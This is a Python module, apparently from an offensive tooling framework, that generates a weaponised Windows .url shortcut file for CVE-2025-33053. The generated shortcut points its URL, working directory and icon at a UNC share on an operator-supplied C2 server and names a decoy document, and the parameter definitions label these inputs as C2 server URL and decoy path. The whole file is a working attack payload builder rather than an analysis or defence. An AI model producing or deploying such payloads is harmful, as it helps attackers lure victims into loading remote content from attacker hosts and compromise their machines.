import os
import logging
from payload_generator import PayloadGenerator

logger = logging.getLogger(__name__)

class URLPayloadGenerator(PayloadGenerator):
    """Generates .url payloads, specifically for CVE-2025-33053."""

    def generate(self, payload_type, params=None):
        """
        Generate a .url payload for the specified CVE.

        Args:
            payload_type (str): The type of .url payload to generate.
            params (dict, optional): Parameters for the payload.
                                     - 'c2_url': The C2 server URL.
                                     - 'decoy_path': The path to the decoy document.

        Returns:
            str: The filepath of the generated payload.
        """
        params = params or {}
        if payload_type == 'cve_2025_33053':
            c2_url = params.get('c2_url')
            decoy_path = params.get('decoy_path')

            if not c2_url or not decoy_path:
                raise ValueError("c2_url and decoy_path are required for CVE-2025-33053 payload.")

            content = f"""
[InternetShortcut]
URL=file:///\\{c2_url}\\reports\\{os.path.basename(decoy_path)}
WorkingDirectory=\\\\{c2_url}\\reports\\
IconFile=\\\\{c2_url}\\reports\\icon.ico
"""
            filename = f"cve_2025_33053.url"
            return self.save_payload(filename, content)
        else:
            raise ValueError(f"Unknown URL payload type: {payload_type}")

    def get_available_payloads(self):
        """Return a list of available .url payload types."""
        return ['cve_2025_33053']

    def get_payload_params_definition(self, payload_name: str) -> list[dict]:
        """Return parameter definitions for the CVE-2025-33053 payload."""
        if payload_name == 'cve_2025_33053':
            return [
                {
                    'name': 'c2_url',
                    'label': 'C2 Server URL',
                    'type': 'string',
                    'default': '127.0.0.1:8080',
                    'description': 'The URL of the C2 server.',
                    'required': True,
                },
                {
                    'name': 'decoy_path',
                    'label': 'Decoy Document Path',
                    'type': 'string',
                    'default': 'decoy.pdf',
                    'description': 'The path to the decoy document.',
                    'required': True,
                }
            ]
        return []
